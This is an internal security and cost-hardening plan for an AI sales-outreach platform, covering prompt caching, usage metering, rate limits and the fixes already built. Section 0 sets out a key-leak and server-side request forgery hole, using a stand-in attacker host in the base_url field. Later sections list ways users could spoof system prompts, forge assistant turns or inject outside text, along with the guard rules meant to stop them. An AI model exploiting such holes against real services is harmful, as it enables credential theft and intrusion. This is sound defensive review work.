# 18. AI cost, guardrails and security hardening

Goal: every AI call costs us as little as it can without users noticing; users get a generous allowance; nobody can use our AI for
unrelated work, spam it, or attack the platform through it.

Status: Phases 0–8 built 2026-12-07 (not committed, not deployed); Phase 9 not built. See "Implementation status" at the end.
Written 2026-12-07 from a code review of `main`. Revised the same day after reading every AI call site.

User allowance stance (decided 2026-12-07): be generous. Limits exist only as abuse backstops, run in log-only mode first, and are set
from real usage, not guesses.

---

## 0. Fix first: platform AI keys can leak (hotfix, half a day)

Found while reading the call sites; the first review missed it because it looked only at the three assistants.

`POST /api/enrichment/copilot-chat` (any signed-in user: permission `None` in `core/permissions.py:131`; also mounted as
`/enrichment/open-chat`) and `POST /api/email-outreach/ai/draft` accept `api_key`, `provider`, `model` and `base_url` from the request body.

From the code:
- with no `api_key` in the body, `llm_gateway.resolve_llm_credentials` picks **our platform key** and uses the caller's `base_url` when the
  platform connection has none (`cfg.base_url or burl`), and always in the environment-key fallback (`burl or default_url`);
- `_call_openai_compatible` then posts to `<base_url>/chat/completions` with `Authorization: Bearer <platform key>`.

So a request with `"base_url": "https://attacker.example"` probably hands our xAI/OpenAI/DeepSeek key to that server. The same field lets
the backend be pointed at internal addresses (Postgres, Redis, the cloud metadata address): a server-side request forgery. The Anthropic
path is not affected (fixed URL).

Not yet confirmed on the live server: whether the platform `LLM:*` connections have a `base_url` saved (if they do, only the environment
fallback leaks). Either way the hole is real for the fallback.

Fix:
1. Server ignores `api_key`, `provider`, `model`, `base_url` from request bodies on both routes, except for staff (admin portal test
   tools), and never pairs a platform key with a caller-supplied URL anywhere in `resolve_llm_credentials`.
2. Any caller-supplied URL that is still allowed (an organisation's own model on the Data sources screen) goes through the
   `safe_fetch` address checks.
3. Rotate the platform AI keys after the fix ships, since we cannot tell from here whether they were taken.
4. Regression tests: a request with `base_url` never reaches anything but the provider's own URL; platform key never leaves with a
   custom URL.

The voice live-call screen (`CallingWorkspace.jsx:2479`) does not send these fields, so normal use is unaffected.

---

## 1. Current setup

### 1.1 AI call sites

| Where | What | Output cap | Usage recorded |
|---|---|---|---|
| `lead_assistant.py` (Leads chat) | up to 4 tool rounds + final answer | 500 / 400 | yes (`leadgen`) |
| `assistant_engine.py` (Voice, Social chats) | same loop | 500 / 400 | yes |
| `plugin_assistant._generate` (greeting, caption) | one extra call | 450–500 | yes |
| `enrichment.py` copilot-chat (Voice calling screen chat, older Leads chat) | one call | 2048 default | yes |
| `voice_modular.py` live calls | streamed reply every caller turn, plus a booking tool pre-pass | 300 pre-pass | **no** (no `db` passed) |
| `scheduler.py` `chat_plan` (post planner) | one call | up to 6000 | **no** (no scope/db) |
| `post_writer.py` (post batches) | one call per batch | 1400 per post + 400 | own recording |
| `brand_voice.py` | one call, input up to 16k chars | 1200 | **no** |
| `email_writer.py`, `email_outreach` `/ai/draft` | email drafts | per caller / 2048 | yes |
| `call_summary.py` | one per finished call | small | yes |
| `inbox_reader.py` | reply sorting | 40 | yes |
| `lead_filters`, `phrase_understanding`, `business_lookup`, `icp`, `data_source_scraper`, `enrichment_service` | structured extraction | 200–800 | yes |

### 1.2 Cost tracking

- `ai_usage` stores org, plugin, provider, model, input and output tokens, cost. It has **no user** column, so per-user use is unknown.
- Cached input tokens are not read from provider responses, and `ProviderPrice` has no cached-input price: once caching works, the
  recorded cost will be too high and the saving cannot be shown.
- Live voice calls, the post planner and brand voice do not record usage at all, so the biggest spend may be invisible today.

### 1.3 Prompt shape (what decides cache hits)

- Tool results are spliced into the **system** prompt every round, and the system prompt comes before the chat history. Each round
  therefore changes the start of the prompt, and the provider cannot reuse anything after it.
- `assistant_engine._prompt` puts the data rule before the context in round 0 and after it in later rounds (Leads does not), so even
  the fixed part changes between rounds for Voice and Social.
- The final-answer call drops the tool list, which changes the prompt start again.
- Anthropic caching is switched on only for streamed calls; normal calls and tool calls do not ask for it. OpenAI, xAI and DeepSeek
  cache automatically when the start of the prompt repeats, so for them the fix is the prompt order.

Which model the platform keys use in production is not in the repo (it is in the Platform Keys admin screen). Savings below depend on it.

### 1.4 Security: already in place

bcrypt passwords and short-lived tokens, login lockout, per-route permissions, Postgres row-level security per organisation, CORS
allow-list, HSTS and frame headers, `safe_fetch` for pasted links, secrets redacted from logs, localhost-only ports in
`docker-compose.override.yml`, untrusted-data fencing in the assistants, and confirm-on-screen for anything that costs or changes data.

### 1.5 Security: gaps

AI
1. All three assistants and copilot-chat tell the model to answer anything ("unrestricted", "any topic", "coding"); the gateway's
   default system prompt says the same.
2. Copilot-chat passes the browser's `messages` straight through, and the gateway keeps `system` roles: a user can send their own system
   prompt. No length limits on it, no rate limit, 2048-token answers.
3. Assistants trust browser-sent history (forged assistant turns); Voice and Social allow 8,000-character messages.
4. Our own instructions to the model are wrapped as untrusted data, which tells the model to ignore them.
5. When the final call fails, raw internal notes are shown to the user.
6. No input check (jailbreaks, abuse) or output check (leaked prompt, invented contact details).
7. Copilot-chat's credit check never runs: paid web discovery (`discover_new_target_accounts`) runs for voice, email and scheduler
   chats with no check, because the check only runs for `leadgen`, which never reaches discovery. To confirm whether discovery charges
   inside itself.
8. Area-limited users can read out-of-area calls and transcripts in the Voice chat, and org-wide campaign and mailbox figures in Leads.
9. The Leads chat has its own copy of the turn loop; it has drifted from the shared one.
10. The live voice agent, inbound email replies, forms and scraped pages feed outside text into prompts without the fence.

Platform

11. No API-wide rate limit; only login, sign-up, forms and the chat burst limit (in process memory, so it multiplies with workers).
12. nginx allows 50 MB bodies on every route.
13. `docker-compose.yml` has a hard-coded fallback database password and publishes ports on all interfaces without the override file.
14. Redis has no password.
15. No Content-Security-Policy on the main app.
16. No WAF or bot protection in the repo; Cloudflare and host firewall status unknown.

---

## 2. Phases

Each phase ships on its own, with tests, and changes nothing users see unless stated.

### Phase 0. Key-leak hotfix (half a day) — section 0 above.

### Phase 1. Measure everything (1 day)

Nothing can be tuned or limited fairly without this.

- Add `operator_id` to `ai_usage` (migration) and fill it from the request context.
- Put the org and user in a request-scoped context variable so the gateway records usage for **every** call, including those that pass
  no `db` (voice live calls, post planner, brand voice) through a background session.
- Read cached-token fields from each provider (`cached_tokens`, `cache_read_input_tokens`, `cache_creation_input_tokens`,
  `prompt_cache_hit_tokens`) and store them; add a cached-input price to `ProviderPrice` and use it in `_cost`.
- Admin portal: AI cost per day by plugin, organisation and user; top users; cost per assistant message.

Run for a week before setting any limit numbers.

### Phase 2. Cut cost per call (2 days)

Invisible to users. Proved with Phase 1 numbers before and after.

1. **Static prompt start.** System prompt and tool list stay the same for every round and every user of a plugin. Business profile,
   filters, screen and memory move into a context message after the system prompt. Tool results are appended at the end as tool
   messages (the providers' native format), not spliced into the system prompt. Rounds 2–4 then reuse almost the whole prompt.
2. **Same tools on the final call** (with the model told to answer, not call), so the final answer reuses the cache too.
3. **Anthropic caching on every call**: `cache_control` on the system prompt and tool list in `_call_anthropic` and the tools call, not
   only streaming.
4. **Smaller Leads tool list**: shorter descriptions, rarely used filter fields moved behind a "more filters" argument.
5. **No model call for fixed answers**: credits, list names, "open screen" requests answered from code.
6. **Right-size output caps**: post planner 6000 and copilot-chat 2048 lowered to what replies actually use (from Phase 1 data), with
   the truncation flag watched so no answer gets cut.
7. **Voice calls**: the per-turn system prompt kept fixed for the whole call so every caller turn reuses it; booking pre-pass only
   when the booking pattern matches (already) and sharing the same prompt start.
8. **Reuse the pooled HTTP client** in `_call_anthropic` and `_call_openai_compatible` (they open a new connection per call; faster,
   not cheaper).

Optional, tested on the evaluation set first: a cheaper model for tool choice, the main model only for written answers.

Expected: cached input is billed at a fraction of normal input by all four main providers, and most of each message's input is the
repeated part, so a large share of input cost should go. The exact saving depends on the production model; Phase 1 will show it.

### Phase 3. Scope and prompt fixes (1 day)

- One shared scope rule for all assistants and copilot-chat: help with this product and the person's own outreach, including sales and
  marketing advice for their business; politely decline anything else. Remove "unrestricted / any topic / coding" from copilot-chat and
  the gateway's default prompt.
- Copilot-chat: drop `system` roles from browser messages, same length limits as the assistants, same guard.
- Fix the credit check so paid discovery is checked for every plugin.
- Our instructions unfenced, outside data fenced; no raw notes as fallback; fix the `AGENT_PROMPT` missing space.

### Phase 4. Generous limits, log-only first (1.5 days)

- One `assistant_limits` service, Redis-backed and shared across workers, Postgres fallback; used by the three assistants,
  copilot-chat, `/ai/draft` and `profile-from-site`.
- Counts messages and real tokens (from Phase 1) per user and per organisation.
- Starting ceilings, deliberately high, adjusted after a week of log-only data:
  - per user: 30 messages a minute; daily backstop well above the heaviest real user seen in Phase 1
  - per organisation: daily token backstop well above the heaviest real organisation
  - per message: 2,000 characters, 8 history turns of 1,500 characters, at most 5 model calls
- Plans can raise any number (`plan_rules`). Clear message with reset time when hit.
- Signed history: each assistant reply carries a server signature; unsigned or altered assistant turns are dropped (old chats accepted
  for a grace period after release).

### Phase 5. Input and output checks (2 days)

- Cheap rules on every message (jailbreak phrases, fence markers, repeated text, huge code blocks); a small classifier call only when
  the rules are unsure. Off-topic and injection get the polite refusal without tools.
- Output check: no system-prompt text, fence markers, raw tool names, or emails/phones not returned by a tool this turn.
- `assistant_flags` table; repeated flags show in the admin portal (automatic pause only if you decide so, see section 4).
- Refusals logged so the scope rule can be tuned; the evaluation set (Phase 9) must pass before release.

### Phase 6. Data access and one loop (1.5 days)

- Area limits on Voice `find_call`, `call_transcript`, `call_results`; Leads `customer_profile`, campaigns list, mailboxes.
- Leads chat moved onto `assistant_engine.events`; copied loop deleted.

### Phase 7. Other AI entry points (2 days)

- Live voice agent: fixed guard section in the call prompt (stay on purpose, never reveal instructions, end politely on abuse), turn
  and length caps per call, booking tool arguments checked in code.
- Inbound email, forms, scraped pages: fenced before any prompt; classifier answers limited to fixed choices.

### Phase 8. API, nginx and server (2 days + server time)

- Redis-backed rate limit for every route, with route groups (default, expensive, public); log-only for a week first.
- nginx: `limit_req` / `limit_conn` per IP; 1 MB body limit by default, 50 MB only on upload routes; CSP in report-only, then enforced.
- Compose: no default database password, ports bound to 127.0.0.1 in the base file, Redis password.
- Server (with you): firewall allowing only SSH (keys only), 80, 443 and the LiveKit/SIP UDP range; Cloudflare WAF and bot rules;
  fail2ban; tested database restore.

### Phase 9. Monitoring and evaluation (1 day, then ongoing)

- Daily cost alert per organisation when spend jumps; admin views for flags and top users.
- Evaluation set: 50 real questions per assistant and 30 off-topic and attack attempts, run before every prompt or model change.

---

## 3. Order and effort

| Phase | What | Effort | Users notice? |
|---|---|---|---|
| 0 | Key-leak hotfix, key rotation | 0.5 day | No |
| 1 | Measure every call, per user, cached tokens | 1 day | No |
| 2 | Cut cost per call | 2 days | No (faster, if anything) |
| 3 | Scope rule, copilot-chat fixes, credit check | 1 day | Only off-topic requests are declined |
| 4 | Generous limits, log-only first | 1.5 days | Only abusers |
| 5 | Input and output checks | 2 days | Only abusers |
| 6 | Area limits, one loop | 1.5 days | Area-limited users stop seeing out-of-area data (intended) |
| 7 | Voice agent, inbound text | 2 days | No |
| 8 | API limits, nginx, server | 2 days + server | No |
| 9 | Monitoring, evaluation set | 1 day | No |

About 14.5 working days. Phase 0 should go out on its own, now.

## 4. Decisions needed

1. Approve the Phase 0 hotfix now, and who rotates the platform AI keys (I can list exactly which ones).
2. Scope: decline anything not about the product or the person's own outreach, while allowing sales and marketing advice for their
   business?
3. Repeated abuse: flag for an admin only, or also pause the user automatically for 24 hours?
4. Is the server behind Cloudflare, and is a host firewall set up?
5. Mailboxes for area-limited users: hide, or show counts only?
6. Cheaper model for tool choice: try it (behind the evaluation set) or not now?

## 5. Not reviewed yet

Webhooks (Telnyx, Stripe, social networks) signature checks, file uploads (type and content checks), the partner `/v1` API limits,
OAuth token storage, and dependency vulnerabilities. A separate pass is needed before claiming the whole platform is covered.

---

## 6. Implementation status (2026-12-07)

Built, uncommitted, not deployed.

| Phase | What was built | Where |
|---|---|---|
| 0 | Platform, env and own-AI keys never go to a caller-sent address; copilot-chat and email AI draft no longer accept key, model, provider or address | `llm_gateway.resolve_llm_credentials`, `api/enrichment.py`, `api/email_outreach.py` |
| 1 | Usage per person (`ai_usage.operator_id`), cached tokens, streamed calls recorded, every call has a scope; `GET /api/admin-api/ai-usage/people` | `llm_gateway._record`, `ai_pricing.usage_by_person`, migration `2026_12_26_ai_usage_person_and_cache` |
| 2 | Fixed prompt first, then `[[cache-split]]`, then company/screen context; Anthropic `cache_control`; tool results moved out of the system prompt into a message; history capped at 8 turns × 1500 chars; cached price per model | `assistant_engine.system_prompt/results_message/run_rounds`, `ProviderPrice.price_cached_in_usd` |
| 3 | Shared `SCOPE_RULE` in every assistant; "any topic" default prompt removed; copilot "unrestricted" wording removed | `llm_gateway.SCOPE_RULE` |
| 4 | Burst limits always on (30/min per person, 300/min per company); daily ceilings (1,000 messages / 5M tokens per person, 10,000 / 50M per company) log-only until `AI_LIMITS_ENFORCE=1`; plan rules `assistant_day`, `assistant_day_user` override | `services/assistant_limits.py` |
| 5 | Rule-change screening (narrow regex), signed assistant replies (forged history dropped), reply leak check, flags table `assistant_flags` | `assistant_engine.screen_message/sign_reply/clean_history/check_reply` |
| 6 | One shared rounds loop for leads and plugin assistants; voice assistant respects area limits; stored text fenced | `assistant_engine.run_rounds`, `plugin_assistant._in_area` |
| 7 | Call safety rules appended last to every caller prompt (template and xAI); inbox reply classifier fences the email | `conversation_engine.CALL_GUARD`, `xai_voice_service`, `inbox_reader.classify` |
| 8 | API-wide limit per person and address (600/1200 a minute, paid paths 60/240), log-only until `API_LIMITS_ENFORCE=1`; startup warning on the default DB password; CSP in report-only mode on `index.html` | `core/api_limits.py`, `main.py`, `frontend/nginx.conf` |

Tests: `tests/test_ai_key_leak.py`, `tests/test_ai_usage_tracking.py`, `tests/test_ai_guardrails.py`, plus updated assistant tests.

Changed from the plan:
- Copilot discovery from Voice/email/scheduler chats still does not use Lead generation credits: `test_revenue` records that as a decision. Open question below.
- nginx `limit_req` and body size not changed: nginx in the container sees the host proxy's address, so every user would share one bucket. The API limit in the app covers it.
- Compose default password left in place (`.env` files do not set `POSTGRES_PASSWORD`); a startup warning instead.

Not built: admin screens for usage per person and for flags, flags endpoint, eval set, cost alerts, LangSmith, a cheaper planning model.

Open: should a web search for leads run from the Voice, email or scheduler chat be charged Lead generation credits? Today it is free.

Server steps (manual): rotate platform AI keys; set `POSTGRES_PASSWORD` and a Redis password; close DB/Redis ports at the firewall; Cloudflare in front; enter cached prices on Model Pricing; after a week of logs, switch on `AI_LIMITS_ENFORCE` and `API_LIMITS_ENFORCE`, then the CSP.
